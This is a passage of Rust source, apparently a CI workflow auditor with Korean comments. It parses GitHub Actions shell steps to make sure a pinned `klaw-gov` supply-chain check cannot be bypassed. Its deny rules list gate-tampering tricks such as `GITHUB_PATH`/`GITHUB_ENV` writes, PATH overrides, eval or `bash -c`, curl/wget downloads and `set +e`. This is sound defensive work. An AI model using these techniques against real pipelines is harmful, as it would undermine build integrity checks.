) {
    if ctl.continuation {
        errs.push(format!(
            "{name}:{}: unterminated backslash line continuation in shell command is forbidden",
            ctl.continuation_line.max(1)
        ));
        ctl.continuation = false;
        ctl.continuation_buf.clear();
    }
}

/// `strict_persistent`: `ci.yml` 본문과 로컬 composite action처럼, 파일시스템 변조·
/// `GITHUB_PATH`/`GITHUB_ENV` 쓰기가 스텝 간 지속돼 게이트를 오염시킬 수 있는 맥락.
/// 이 맥락에서는 지속 변조를 후속 도달성 거부(hijacked)가 아니라 즉시 오류로 거부한다.
#[allow(clippy::too_many_arguments)]
fn audit_ci_run_script_line(
    name: &str,
    line_no: usize,
    raw_line: &str,
    saw_klaw_gov_rev: &mut bool,
    klaw_gov_rev: &mut Option<String>,
    saw_klaw_gov_supply_chain: &mut bool,
    ctl: &mut ShellControlState,
    strict_persistent: bool,
    errs: &mut Vec<String>,
) {
    // 히어독 본문·다중행 문자열·연속줄 안에 숨긴 지속 변조도 strict 맥락에서는 즉시 거부한다.
    if strict_persistent
        && (ctl.heredoc.is_some() || ctl.quote.is_some() || ctl.continuation)
        && (raw_line.contains("GITHUB_PATH")
            || raw_line.contains("GITHUB_ENV")
            || raw_line.contains("${!")
            || token_mentions_gate_bin_path(raw_line.trim()))
    {
        errs.push(format!(
            "{name}:{line_no}: persistent gate mutation (`GITHUB_PATH`/`GITHUB_ENV`/gate binary/indirect expansion) hidden in heredoc, multi-line string, or continuation is forbidden"
        ));
    }
    let raw_trim = raw_line.trim();
    if let Some(delim) = ctl.heredoc.clone() {
        if raw_trim == delim {
            ctl.heredoc = None;
        }
        return;
    }
    if let Some(q) = ctl.quote {
        if raw_line.contains("klaw-gov") {
            errs.push(format!(
                "{name}:{line_no}: `klaw-gov` must run as a standalone simple command (inline text inside a multi-line `{q}` shell string is forbidden)"
            ));
        }
        advance_shell_quote_state(raw_line, &mut ctl.quote);
        return;
    }
    // Round 10/11: YAML 블록 스칼라(`run: |`)의 기준 들여쓰기만 제거한 실제 셸 물리 줄을 복원하고,
    // 빈 줄·셸 `#` 주석 줄·추가 들여쓰기(`set\` + `  +e`)에서도 셸과 동일하게 백슬래시-개행을 결합한다.
    let raw_no_cr = raw_line.trim_end_matches('\r');
    let lead_spaces = raw_no_cr.len() - raw_no_cr.trim_start_matches(' ').len();
    if !raw_no_cr.trim().is_empty() && ctl.block_content_indent.is_none() {
        ctl.block_content_indent = Some(lead_spaces);
    }
    let script_line = if raw_no_cr.trim().is_empty() {
        ""
    } else {
        let base_ind = ctl
            .block_content_indent
            .unwrap_or(lead_spaces)
            .min(lead_spaces);
        &raw_no_cr[base_ind..]
    };

    let logical: String;
    let logical_line_no: usize;
    let mut from_continuation = false;
    if ctl.continuation {
        let mut buf = std::mem::take(&mut ctl.continuation_buf);
        buf.push_str(script_line);
        let (uncommented, continues_raw) = split_shell_comment_and_continuation(&buf);
        // 빈 물리 줄(`""`)은 직전 줄의 `\`가 그 빈 줄 앞 개행만 제거하고 빈 줄 뒤 개행에서 명령을 끝낸다.
        let continues = !script_line.is_empty() && continues_raw;
        if continues {
            ctl.continuation_buf = uncommented.to_string();
            ctl.continuation = true;
            return;
        }
        ctl.continuation = false;
        logical = uncommented.trim().to_string();
        logical_line_no = ctl.continuation_line;
        from_continuation = true;
    } else {
        if script_line.trim().is_empty() {
            return;
        }
        let (uncommented, continues) = split_shell_comment_and_continuation(script_line);
        if continues {
            ctl.continuation = true;
            ctl.continuation_buf = uncommented.to_string();
            ctl.continuation_line = line_no;
            return;
        }
        logical = uncommented.trim().to_string();
        logical_line_no = line_no;
    }
    if logical.is_empty() {
        return;
    }
    if from_continuation && logical.contains("klaw-gov") {
        errs.push(format!(
            "{name}:{logical_line_no}: `klaw-gov` must run as a standalone simple command (backslash line continuation is forbidden)"
        ));
        ctl.hijacked_reason
            .get_or_insert_with(|| "prior backslash line continuation".into());
        return;
    }
    let line_no = logical_line_no;
    let clean = logical.as_str();
    if strict_persistent && clean.contains("${!") {
        errs.push(format!(
            "{name}:{line_no}: indirect expansion `${{!...}}` is forbidden (prevents assembled `GITHUB_PATH`/`GITHUB_ENV` indirection)"
        ));
        ctl.hijacked_reason
            .get_or_insert_with(|| "prior indirect expansion".into());
    }
    let normalized = normalize_ifs_separators(clean);
    let clean = normalized.as_str();
    let cmds = match split_shell_commands(clean) {
        Ok(c) => c,
        Err(msg) => {
            if msg.contains("unclosed quote") {
                if clean.contains("klaw-gov") {
                    errs.push(format!(
                        "{name}:{line_no}: `klaw-gov` must run as a standalone simple command (inside multi-line shell quote string is forbidden)"
                    ));
                }
                let mut q: Option<char> = ctl.quote;
                advance_shell_quote_state(clean, &mut q);
                ctl.quote = q;
                ctl.continuation = false;
                return;
            }
            if msg.contains("backslash line continuation") {
                if clean.contains("klaw-gov") {
                    errs.push(format!(
                        "{name}:{line_no}: `klaw-gov` must run as a standalone simple command (backslash line continuation is forbidden)"
                    ));
                }
                ctl.continuation = true;
                return;
            }
            ctl.continuation = false;
            if clean.contains("klaw-gov") {
                errs.push(format!(
                    "{name}:{line_no}: malformed `klaw-gov` shell line: {msg}"
                ));
            }
            return;
        }
    };

    // here-document 시작(`cat <<'EOF'` 등)을 기록해 본문 줄을 명령으로 오인하지 않는다.
    'heredoc: for (raw_words, _) in &cmds {
        for i in 0..raw_words.len() {
            let w = raw_words[i].as_str();
            if let Some(rest) = w.strip_prefix("<<") {
                if rest.starts_with('<') {
                    continue;
                }
                let rest = rest.strip_prefix('-').unwrap_or(rest);
                let delim = if rest.is_empty() {
                    raw_words.get(i + 1).cloned().unwrap_or_default()
                } else {
                    rest.to_string()
                };
                let delim = delim.trim_matches(|c| c == '\'' || c == '"').to_string();
                if !delim.is_empty()
                    && delim
                        .chars()
                        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.'))
                {
                    ctl.heredoc = Some(delim);
                    break 'heredoc;
                }
            }
        }
    }

    let leading_operator = clean.starts_with("&&")
        || clean.starts_with("||")
        || clean.starts_with('|')
        || clean.starts_with(';')
        || clean.starts_with('&');
    let line_conditional = leading_operator || ctl.pending_operator || cmds.len() != 1;
    let mut last_op = ShellOp::None;
    for (raw_words, op) in &cmds {
        last_op = *op;
        if raw_words.as_slice() == ["{"] {
            ctl.brace_depth += 1;
            ctl.pending_fn_body = false;
            continue;
        }
        if raw_words.as_slice() == ["}"] {
            ctl.brace_depth = ctl.brace_depth.saturating_sub(1);
            continue;
        }
        let (fn_hdr, rem_words) = strip_shell_fn_header(raw_words);
        let is_fn_def = fn_hdr.is_some();
        let was_pending_fn = ctl.pending_fn_body;
        if let Some(fname) = fn_hdr {
            if fname == "klaw-gov"
                || fname == "cargo"
                || fname.ends_with("/klaw-gov")
                || fname.ends_with("/cargo")
            {
                errs.push(format!(
                    "{name}:{line_no}: shell function `{fname}` shadowing required supply-chain command is forbidden"
                ));
                ctl.hijacked_reason = Some(format!("shell function shadowing `{fname}`"));
            }
            if rem_words.iter().any(|w| w.contains("klaw-gov")) {
                errs.push(format!(
                    "{name}:{line_no}: `klaw-gov` must run as a standalone simple command (wrapping inside shell function `{fname}` is forbidden)"
                ));
            }
            if rem_words.is_empty() {
                ctl.pending_fn_body = true;
                continue;
            }
        }

        let pre_paren_depth = ctl.paren_depth;
        for tok in rem_words {
            if tok == "(" {
                ctl.paren_depth += 1;
                ctl.pending_fn_body = false;
            } else if tok == ")" {
                ctl.paren_depth = ctl.paren_depth.saturating_sub(1);
            }
        }

        for tok in rem_words {
            if is_env_assignment_word(tok) {
                if let Some((var_name, value)) = tok.split_once('=') {
                    let append = var_name.ends_with('+');
                    let clean_var = var_name.trim_end_matches('+');
                    if is_sensitive_gate_env_var(var_name) {
                        let reason = format!("prior `{clean_var}` override");
                        ctl.hijacked_reason.get_or_insert(reason);
                    }
                    // 리터럴 조립 추적: `f=GITHUB_P; f+=ATH`처럼 조각으로 만든
                    // 민감 대상 이름을 조립 완성 시점에 거부한다.
                    if value.contains('$') || value.contains('`') {
                        let known = expand_known_var_refs(value, &ctl.var_values);
                        match known {
                            Some(v) => {
                                if append {
                                    ctl.var_values
                                        .entry(clean_var.to_string())
                                        .or_default()
                                        .push_str(&v);
                                } else {
                                    ctl.var_values.insert(clean_var.to_string(), v);
                                }
                                ctl.tainted_vars.remove(clean_var);
                            }
                            None => {
                                ctl.var_values.remove(clean_var);
                                ctl.tainted_vars.insert(clean_var.to_string());
                            }
                        }
                    } else if append {
                        ctl.var_values
                            .entry(clean_var.to_string())
                            .or_default()
                            .push_str(value);
                        ctl.tainted_vars.remove(clean_var);
                    } else {
                        ctl.var_values
                            .insert(clean_var.to_string(), value.to_string());
                        ctl.tainted_vars.remove(clean_var);
                    }
                    if strict_persistent {
                        if let Some(assembled) = ctl.var_values.get(clean_var) {
                            if assembled_value_is_sensitive_target(assembled) {
                                errs.push(format!(
                                    "{name}:{line_no}: assembled sensitive target in variable `{clean_var}` is forbidden (prevents indirect `GITHUB_PATH`/`GITHUB_ENV`/gate-binary indirection)"
                                ));
                                ctl.hijacked_reason.get_or_insert_with(|| {
                                    "prior assembled sensitive target".into()
                                });
                            }
                        }
                    }
                }
            }
            // 파라미터 대입 `${PATH:=/tmp/fake}`도 민감 변수 변이다.
            if let Some(pos) = tok.find("${") {
                let rest = &tok[pos + 2..];
                let name_end = rest
                    .find(|c: char| !(c == '_' || c.is_ascii_alphanumeric()))
                    .unwrap_or(rest.len());
                let (pname, after) = rest.split_at(name_end);
                if is_sensitive_gate_env_var(pname)
                    && (after.starts_with(":=") || after.starts_with('='))
                {
                    let reason = format!("prior parameter assignment `{pname}` override");
                    ctl.hijacked_reason.get_or_insert(reason);
                }
            }
            // 산술 대입 `((PATH=/tmp/fake))` / `for ((PATH=...))`도 민감 변수 변이다.
            if tok.contains("((") {
                if let Some((lhs, _)) = tok.split_once('=') {
                    let lhs = lhs.trim_start_matches('(');
                    if is_sensitive_gate_env_var(lhs) {
                        let reason = format!("prior arithmetic `{lhs}` override");
                        ctl.hijacked_reason.get_or_insert(reason);
                    }
                }
            }
        }

        // `for PATH in ...` / `select PATH in ...`: 루프 변수는 종료 후에도 유지된다.
        {
            let mut it = rem_words.iter().filter(|w| !is_env_assignment_word(w));
            if let Some(first) = it.next() {
                if first == "for" || first == "select" {
                    if let Some(var_tok) = it.next() {
                        let var_name = var_tok.trim_start_matches('(');
                        if is_sensitive_gate_env_var(var_name) {
                            let reason = format!("prior `{first}` loop `{var_name}` override");
                            ctl.hijacked_reason.get_or_insert(reason);
                        }
                        ctl.var_values.remove(var_name);
                        ctl.tainted_vars.insert(var_name.to_string());
                    }
                }
            }
        }

        let cmd_word = rem_words
            .iter()
            .find(|w| !is_env_assignment_word(w))
            .map(String::as_str);
        match cmd_word {
            Some("if") | Some("for") | Some("while") | Some("until") | Some("case") => {
                ctl.block_depth += 1;
                if cmd_word == Some("case") {
                    ctl.case_depth += 1;
                }
                ctl.pending_fn_body = false;
            }
            Some("fi") | Some("done") | Some("esac") => {
                ctl.block_depth = ctl.block_depth.saturating_sub(1);
                if cmd_word == Some("esac") {
                    ctl.case_depth = ctl.case_depth.saturating_sub(1);
                }
            }
            _ => {}
        }

        // Round 10 (validNB-1): `case` 패턴 종결자 `)` 뒤에 이어지는 명령 목록
        // (`x) set +e;;` 의 `set +e`)은 별도 단순 명령으로 감사한다. 종전에는 첫 토큰
        // 기준 판정이 패턴 토큰(`x`)을 명령어로 보아 errexit 비활성화를 놓쳤다.
        // 중첩 `case ... y) ...`도 반복 분할하며, 패턴 앞 중첩 `case`/`esac` 키워드를
        // 깊이에 반영한다(첫 토큰은 위 cmd_word 판정에서 이미 반영됨).
        let mut case_pattern_split = false;
        let mut rem_words: &[String] = rem_words;
        let mut first_case_iter = true;
        loop {
            if ctl.case_depth == 0 {
                break;
            }
            if !first_case_iter && !rem_words.iter().any(|w| w == "case") {
                break;
            }
            let Some(close_idx) = find_case_pattern_terminator(rem_words) else {
                break;
            };
            let skip_idx = if first_case_iter {
                rem_words.iter().position(|w| !is_env_assignment_word(w))
            } else {
                None
            };
            for (ti, w) in rem_words[..close_idx].iter().enumerate() {
                if Some(ti) == skip_idx {
                    continue;
                }
                if w == "case" {
                    ctl.case_depth += 1;
                    ctl.block_depth += 1;
                } else if w == "esac" {
                    ctl.case_depth = ctl.case_depth.saturating_sub(1);
                    ctl.block_depth = ctl.block_depth.saturating_sub(1);
                }
            }
            first_case_iter = false;
            case_pattern_split = true;
            rem_words = &rem_words[close_idx + 1..];
        }

        let mut idx = 0usize;
        let mut prefix_conditional = false;
        while idx < rem_words.len() {
            let w = rem_words[idx].as_str();
            if is_env_assignment_word(w) {
                idx += 1;
                continue;
            }
            if is_shell_control_word(w) {
                prefix_conditional = true;
                idx += 1;
                continue;
            }
            break;
        }
        let simple_ok = !line_conditional
            && !prefix_conditional
            && !case_pattern_split
            && !is_fn_def
            && !was_pending_fn
            && ctl.block_depth == 0
            && ctl.brace_depth == 0
            && pre_paren_depth == 0
            && ctl.paren_depth == 0
            && ctl.hijacked_reason.is_none()
            && *op == ShellOp::None;
        let words = &rem_words[idx..];
        if words.is_empty() {
            continue;
        }
        let (argv_words, proc_subst_cmds, had_redirection) = extract_argv_and_proc_substs(words);
        let simple_ok = simple_ok && !had_redirection;

        // `env -C /tmp`·`env --chdir` 및 `env $c=...` 간접 환경변수 덮어쓰기도 차단한다.
        for cmd_slice in std::iter::once(&argv_words).chain(proc_subst_cmds.iter()) {
            for (wi, w) in cmd_slice.iter().enumerate() {
                if w.rsplit('/').next().unwrap_or(w.as_str()) == "env" {
                    for arg in &cmd_slice[wi + 1..] {
                        if arg == "--" {
                            break;
                        }
                        if matches!(arg.as_str(), "-C" | "-S" | "--chdir" | "--split-string")
                            || arg.starts_with("--chdir=")
                            || arg.starts_with("--split-string=")
                        {
                            if strict_persistent {
                                errs.push(format!(
                                    "{name}:{line_no}: `env {arg}` directory/command indirection is forbidden"
                                ));
                            }
                            ctl.hijacked_reason
                                .get_or_insert_with(|| format!("prior `env {arg}` override"));
                        } else if let Some((lhs, _)) = arg.split_once('=') {
                            if lhs.contains('$') {
                                if strict_persistent {
                                    errs.push(format!(
                                        "{name}:{line_no}: indirect `env` variable assignment `{arg}` is forbidden"
                                    ));
                                }
                                ctl.hijacked_reason
                                    .get_or_insert_with(|| "prior indirect `env` override".into());
                            } else if is_sensitive_gate_env_var(lhs) {
                                ctl.hijacked_reason
                                    .get_or_insert_with(|| format!("prior `env {lhs}` override"));
                            }
                        } else if !arg.starts_with('-') {
                            break;
                        }
                    }
                }
            }
        }

        for cmd_slice in std::iter::once(&argv_words).chain(proc_subst_cmds.iter()) {
            if let Some((bcmd, bcmd_base, tail)) = unwrap_exec_command_words(cmd_slice) {
                if matches!(
                    bcmd_base,
                    "exit"
                        | "exec"
                        | "return"
                        | "eval"
                        | "source"
                        | "."
                        | "trap"
                        | "alias"
                        | "shopt"
                        | "enable"
                        | "hash"
                        | "cd"
                        | "pushd"
                        | "popd"
                        | "chroot"
                ) {
                    let reason = format!("prior `{bcmd}` command");
                    ctl.hijacked_reason.get_or_insert(reason);
                } else if matches!(
                    bcmd_base,
                    "export" | "unset" | "declare" | "typeset" | "local" | "readonly" | "let"
                ) && tail.iter().any(|w| {
                    let lhs = w.split('=').next().unwrap_or("");
                    (!w.starts_with('-') && lhs.contains('$')) || is_sensitive_gate_env_var(lhs)
                }) {
                    if strict_persistent
                        && tail.iter().any(|w| {
                            !w.starts_with('-') && w.split('=').next().unwrap_or("").contains('$')
                        })
                    {
                        errs.push(format!(
                            "{name}:{line_no}: indirect variable name in `{bcmd}` is forbidden"
                        ));
                    }
                    let reason = format!("prior `{bcmd}` environment mutation");
                    ctl.hijacked_reason.get_or_insert(reason);
                } else if bcmd_base == "printf"
                    && (tail.windows(2).any(|pair| {
                        pair[0] == "-v"
                            && (pair[1].contains('$') || is_sensitive_gate_env_var(&pair[1]))
                    }) || tail.iter().any(|w| {
                        w.strip_prefix("-v").is_some_and(|rest| {
                            !rest.is_empty()
                                && (rest.contains('$') || is_sensitive_gate_env_var(rest))
                        })
                    }))
                {
                    if strict_persistent
                        && (tail
                            .windows(2)
                            .any(|pair| pair[0] == "-v" && pair[1].contains('$'))
                            || tail.iter().any(|w| {
                                w.strip_prefix("-v")
                                    .is_some_and(|rest| !rest.is_empty() && rest.contains('$'))
                            }))
                    {
                        errs.push(format!(
                            "{name}:{line_no}: indirect variable name in `printf -v` is forbidden"
                        ));
                    }
                    let reason = "prior `printf -v` sensitive variable mutation".to_string();
                    ctl.hijacked_reason.get_or_insert(reason);
                } else if matches!(bcmd_base, "read" | "readarray" | "mapfile")
                    && tail.iter().any(|w| {
                        !w.starts_with('-')
                            && (w.split('=').next().unwrap_or(w).contains('$')
                                || is_sensitive_gate_env_var(w.split('=').next().unwrap_or(w)))
                    })
                {
                    if strict_persistent
                        && tail.iter().any(|w| {
                            !w.starts_with('-') && w.split('=').next().unwrap_or(w).contains('$')
                        })
                    {
                        errs.push(format!(
                            "{name}:{line_no}: indirect variable name in `{bcmd}` is forbidden"
                        ));
                    }
                    let reason = format!("prior `{bcmd}` sensitive variable mutation");
                    ctl.hijacked_reason.get_or_insert(reason);
                } else if matches!(
                    bcmd_base,
                    "cp" | "mv" | "ln" | "install" | "rm" | "unlink" | "dd" | "tee" | "truncate"
                ) && tail
                    .iter()
                    .any(|w| token_mentions_sensitive_env_or_gate_bin(w))
                {
                    let reason = format!("prior `{bcmd}` gate binary tamper");
                    ctl.hijacked_reason.get_or_insert(reason);
                }
            }
        }
        // --- Round 5/6: 지속 변조·간접 변이의 일반 규칙 ---
        for cmd_slice in std::iter::once(&argv_words).chain(proc_subst_cmds.iter()) {
            if let Some((bcmd, bcmd_base, tail)) = unwrap_exec_command_words(cmd_slice) {
                // Round 9 (validNB-1): 다중행 스크립트에서 `set +e`/`set +o errexit`로 errexit를
                // 끄면 이후 `klaw-gov` 게이트 실패가 후행 `true`/`exit 0`/`echo done`의 성공
                // 종료코드로 마스킹된다. strict 맥락에서는 errexit 비활성화 자체를 거부하고,
                // 비활성화 이후 명령은 hijacked로 표시해 게이트 도달성 판정에서도 제외한다.
                if bcmd_base == "set" {
                    if set_disables_errexit(tail) {
                        if strict_persistent {
                            errs.push(format!(
                                "{name}:{line_no}: disabling errexit via `set +e`/`set +o errexit` is forbidden (would let trailing commands mask a failing `klaw-gov` gate)"
                            ));
                        }
                        ctl.hijacked_reason
                            .get_or_insert_with(|| "prior `set +e` errexit disable".into());
                    } else if strict_persistent
                        && tail.iter().any(|w| w.contains('$') || w.contains('`'))
                    {
                        errs.push(format!(
                            "{name}:{line_no}: dynamic `set` arguments `{}` are forbidden (prevents runtime `set +e`/`set +o errexit`)",
                            tail.join(" ")
                        ));
                        ctl.hijacked_reason
                            .get_or_insert_with(|| "prior dynamic `set` invocation".into());
                    }
                }
                let is_cargo_install =
                    bcmd_base == "cargo" && tail.first().map(String::as_str) == Some("install");
                // 간접 명령어(`$c /tmp`, `cd${x}/tmp`류)는 정적 감사를 우회한다.
                if bcmd.contains('$') {
                    if strict_persistent {
                        errs.push(format!(
                            "{name}:{line_no}: indirect shell command word `{bcmd}` is forbidden"
                        ));
                    }
                    ctl.hijacked_reason
                        .get_or_insert_with(|| "prior indirect shell command".into());
                }
                // eval/source/인라인 인터프리터 코드는 조립된 문자열을 실행해 지속 변조를 숨긴다.
                let inline_code = matches!(bcmd_base, "eval" | "source" | ".")
                    || (matches!(bcmd_base, "bash" | "sh" | "zsh" | "dash" | "ksh")
                        && tail.iter().any(|w| w == "-c"))
                    || (matches!(
                        bcmd_base,
                        "python" | "python3" | "perl" | "ruby" | "node" | "php"
                    ) && tail.iter().any(|w| w == "-c" || w == "-e"))
                    || (matches!(bcmd_base, "pwsh" | "powershell")
                        && tail.iter().any(|w| w.eq_ignore_ascii_case("-command")));
                if inline_code {
                    if strict_persistent {
                        errs.push(format!(
                            "{name}:{line_no}: inline code execution via `{bcmd}` is forbidden (prevents assembled persistent gate mutation)"
                        ));
                    }
                    ctl.hijacked_reason
                        .get_or_insert_with(|| format!("prior inline code execution `{bcmd}`"));
                }
                // 네트워크 다운로드 자체를 strict 맥락에서 금지한다 (받아서 실행·설치하는
                // 지속 변조 체인 차단). 현재 ci.yml에는 다운로드 스텝이 없다.
                if strict_persistent && matches!(bcmd_base, "curl" | "wget") {
                    errs.push(format!(
                        "{name}:{line_no}: network download via `{bcmd}` is forbidden"
                    ));
                    ctl.hijacked_reason
                        .get_or_insert_with(|| format!("prior network download `{bcmd}`"));
                }
                // nameref(`declare -n r=...`)는 이름 조립과 결합해 간접 쓰기를 만든다.
                if matches!(bcmd_base, "declare" | "typeset" | "local" | "readonly")
                    && tail
                        .iter()
                        .any(|w| w.starts_with('-') && !w.starts_with("--") && w[1..].contains('n'))
                {
                    if strict_persistent {
                        errs.push(format!(
                            "{name}:{line_no}: shell nameref (`{bcmd} -n`) is forbidden (prevents indirect `GITHUB_PATH`/`GITHUB_ENV` writes)"
                        ));
                    }
                    ctl.hijacked_reason
                        .get_or_insert_with(|| "prior shell nameref".into());
                }
                if bcmd_base == "getopts"
                    && tail
                        .iter()
                        .any(|w| is_sensitive_gate_env_var(w.split('=').next().unwrap_or(w)))
                {
                    ctl.hijacked_reason.get_or_insert_with(|| {
                        "prior `getopts` sensitive variable mutation".into()
                    });
                }
                // 값을 알 수 없게 되는 대입은 taint로 기록해 쓰기 맥락에서 거부한다.
                if bcmd_base == "printf" {
                    for pair in tail.windows(2) {
                        if pair[0] == "-v" {
                            ctl.var_values.remove(&pair[1]);
                            ctl.tainted_vars.insert(pair[1].clone());
                        }
                    }
                    for w in tail {
                        if let Some(rest) = w.strip_prefix("-v") {
                            if !rest.is_empty() {
                                ctl.var_values.remove(rest);
                                ctl.tainted_vars.insert(rest.to_string());
                            }
                        }
                    }
                }
                if matches!(bcmd_base, "read" | "readarray" | "mapfile") {
                    for w in tail {
                        if !w.starts_with('-') && !w.contains('>') && !w.contains('<') {
                            ctl.var_values.remove(w.as_str());
                            ctl.tainted_vars.insert(w.clone());
                        }
                    }
                }
                // 게이트 바이너리 경로 언급은 명령 종류와 무관하게 변조로 본다
                // (curl/wget 등 비열거 쓰기 명령 포함). 파일시스템 변조는 스텝 간
                // 지속되므로 strict 맥락에서는 즉시 오류다.
                let gate_path_mention = tail.iter().any(|w| token_mentions_gate_bin_path(w));
                let bare_gate_mention = tail.iter().any(|w| {
                    w.trim_matches(|c: char| matches!(c, '"' | '\'' | ';' | ',')) == "klaw-gov"
                });
                if gate_path_mention
                    || (bare_gate_mention && bcmd_base != "klaw-gov" && !is_cargo_install)
                {
                    if strict_persistent {
                        errs.push(format!(
                            "{name}:{line_no}: gate binary tampering via `{bcmd}` is forbidden in every step (filesystem mutation persists across steps)"
                        ));
                    }
                    ctl.hijacked_reason
                        .get_or_insert_with(|| format!("prior `{bcmd}` gate binary tamper"));
                }
                // 쓰기 명령의 목적지가 정적으로 알 수 없는 변수·GitHub 식이면
                // 지속 변조를 숨길 수 있다. 리터럴로 조립이 확인된 목적지만 허용한다.
                if strict_persistent && is_write_command(bcmd_base) {
                    let mut dest_tokens: Vec<&str> = Vec::new();
                    match bcmd_base {
                        "cp" | "mv" | "ln" | "install" | "rsync" | "scp" => {
                            if let Some(last) = tail.iter().rev().find(|w| !w.starts_with('-')) {
                                dest_tokens.push(last.as_str());
                            }
                        }
                        "curl" | "wget" => {
                            let mut ti = 0usize;
                            while ti < tail.len() {
                                let w = tail[ti].as_str();
                                if matches!(w, "-o" | "-O" | "--output" | "--output-document") {
                                    if let Some(v) = tail.get(ti + 1) {
                                        dest_tokens.push(v.as_str());
                                    }
                                } else if w.starts_with("--output=")
                                    || w.starts_with("--output-document=")
                                    || ((w.starts_with("-o") || w.starts_with("-O")) && w.len() > 2)
                                {
                                    dest_tokens.push(w);
                                }
                                ti += 1;
                            }
                        }
                        "dd" => {
                            for w in tail {
                                if w.starts_with("of=") {
                                    dest_tokens.push(w.as_str());
                                }
                            }
                        }
                        _ => {
                            for w in tail {
                                if !w.starts_with('-') {
                                    dest_tokens.push(w.as_str());
                                }
                            }
                        }
                    }
                    for w in dest_tokens {
                        let refs = var_refs_in_token(w);
                        let bad_ref = refs.iter().any(|r| {
                            ctl.var_values
                                .get(r)
                                .is_none_or(|v| assembled_value_is_sensitive_target(v))
                        });
                        if w.contains("${{") || bad_ref {
                            errs.push(format!(
                                "{name}:{line_no}: write command `{bcmd}` with indirect destination `{w}` is forbidden"
                            ));
                            ctl.hijacked_reason.get_or_insert_with(|| {
                                "prior write to indirect destination".into()
                            });
                            break;
                        }
                    }
                }
            }
        }
        // 리다이렉션 대상이 변수·식이면 `GITHUB_PATH` 간접 쓰기를 숨길 수 있다.
        // 명령어 없는 리다이렉션(`>$TARGET_FILE`)도 잡히도록 원본 `words` 전체를 검사한다.
        if strict_persistent {
            let mut wi = 0usize;
            while wi < words.len() {
                let w = words[wi].as_str();
                if w.contains('>') && !w.contains("=>") {
                    let after = w.rsplit('>').next().unwrap_or("");
                    let target: Option<&str> = if after.is_empty() {
                        words.get(wi + 1).map(String::as_str)
                    } else {
                        Some(after)
                    };
                    if let Some(t) = target {
                        let t_clean = t.trim_matches(|c: char| matches!(c, '"' | '\''));
                        let allowed = matches!(
                            t_clean,
                            "$GITHUB_OUTPUT"
                                | "${GITHUB_OUTPUT}"
                                | "$GITHUB_STEP_SUMMARY"
                                | "${GITHUB_STEP_SUMMARY}"
                        );
                        if t_clean.contains('$') && !allowed {
                            errs.push(format!(
                                "{name}:{line_no}: redirection to indirect target `{t_clean}` is forbidden (prevents assembled `GITHUB_PATH`/`GITHUB_ENV` writes)"
                            ));
                            ctl.hijacked_reason.get_or_insert_with(|| {
                                "prior redirection to indirect target".into()
                            });
                        }
                    }
                }
                wi += 1;
            }
        }
        if words.iter().any(|w| {
            (w.contains('>') && token_mentions_sensitive_env_or_gate_bin(w.trim_start_matches('>')))
                || (w == ">"
                    && words
                        .iter()
                        .any(|t| token_mentions_sensitive_env_or_gate_bin(t)))
                || (w == ">>"
                    && words
                        .iter()
                        .any(|t| token_mentions_sensitive_env_or_gate_bin(t)))
        }) {
            ctl.hijacked_reason
                .get_or_insert_with(|| "prior redirection tampering gate binary".into());
        }
        if words
            .iter()
            .any(|w| w.contains("GITHUB_PATH") || w.contains("GITHUB_ENV"))
        {
            if strict_persistent {
                errs.push(format!(
                    "{name}:{line_no}: `GITHUB_PATH`/`GITHUB_ENV` mutation is forbidden (prevents cross-step `PATH`/`BASH_ENV` hijacking)"
                ));
            }
            ctl.hijacked_reason
                .get_or_insert_with(|| "prior `GITHUB_PATH`/`GITHUB_ENV` mutation".into());
        }

        if argv_words.first().map(String::as_str) == Some("cargo")
            && argv_words.get(1).map(String::as_str) == Some("install")
            && argv_words.iter().any(|w| w == "klaw-gov")
        {
            let has_locked = argv_words.iter().any(|w| w == "--locked");
            let has_mutable_ref = argv_words.iter().any(|w| {
                w == "--tag"
                    || w == "--branch"
                    || w.starts_with("--tag=")
                    || w.starts_with("--branch=")
            });
            let git_ok = argv_words.windows(2).any(|pair| {
                pair[0] == "--git"
                    && matches!(
                        pair[1].as_str(),
                        "https://github.com/klaw-lean4/klaw-spec"
                            | "https://github.com/klaw-lean4/klaw-spec.git"
                    )
            });
            let rev_ok = argv_words
                .windows(2)
                .any(|pair| pair[0] == "--rev" && is_lower_hex_40(&pair[1]));
            let has_redirected_install = argv_words.iter().any(|w| {
                w == "--root"
                    || w.starts_with("--root=")
                    || w == "--bin"
                    || w.starts_with("--bin=")
                    || w == "--target-dir"
                    || w.starts_with("--target-dir=")
            });
            if simple_ok
                && has_locked
                && !has_mutable_ref
                && !has_redirected_install
                && git_ok
                && rev_ok
            {
                *saw_klaw_gov_rev = true;
                if let Some(pin) = argv_words
                    .windows(2)
                    .find(|pair| pair[0] == "--rev" && is_lower_hex_40(&pair[1]))
                {
                    if let Some(prev) = klaw_gov_rev.as_deref() {
                        if prev != pin[1] {
                            errs.push(format!(
                                "{name}:{line_no}: conflicting `klaw-gov` `--rev` pins (`{prev}` vs `{}`)",
                                pin[1]
                            ));
                        }
                    } else {
                        *klaw_gov_rev = Some(pin[1].clone());
                    }
                }
            } else if !simple_ok {
                let detail = ctl
                    .hijacked_reason
                    .as_deref()
                    .unwrap_or("conditional/short-circuit/function/block/negation");
                errs.push(format!(
                    "{name}:{line_no}: `cargo install ... klaw-gov` must run as a standalone simple command (unreachable, shadowed, or non-simple execution: {detail})"
                ));
            } else {
                errs.push(format!(
                    "{name}:{line_no}: `cargo install ... klaw-gov` must pin `--locked --git https://github.com/klaw-lean4/klaw-spec --rev <40-hex>` without `--tag`/`--branch`/`||`"
                ));
            }
        } else if argv_words.first().map(String::as_str) == Some("klaw-gov")
            && argv_words.get(1).map(String::as_str) == Some("supply-chain-check")
        {
            let root_args: Vec<&str> = argv_words
                .windows(2)
                .filter(|pair| pair[0] == "--root")
                .map(|pair| pair[1].as_str())
                .collect();
            let root_ok =
                root_args == ["."] && !argv_words.iter().any(|w| w.starts_with("--root="));
            if simple_ok && root_ok {
                *saw_klaw_gov_supply_chain = true;
            } else if !simple_ok {
                let detail = ctl
                    .hijacked_reason
                    .as_deref()
                    .unwrap_or("conditional/short-circuit/function/block/negation");
                errs.push(format!(
                    "{name}:{line_no}: `klaw-gov supply-chain-check` must run as a standalone simple command (unreachable, shadowed, or non-simple execution: {detail})"
                ));
            } else {
                errs.push(format!(
                    "{name}:{line_no}: `klaw-gov supply-chain-check` must pass `--root .` without `||` fallback"
                ));
            }
        }
    }
    ctl.pending_operator = matches!(last_op, ShellOp::And | ShellOp::Or | ShellOp::Pipe);
}

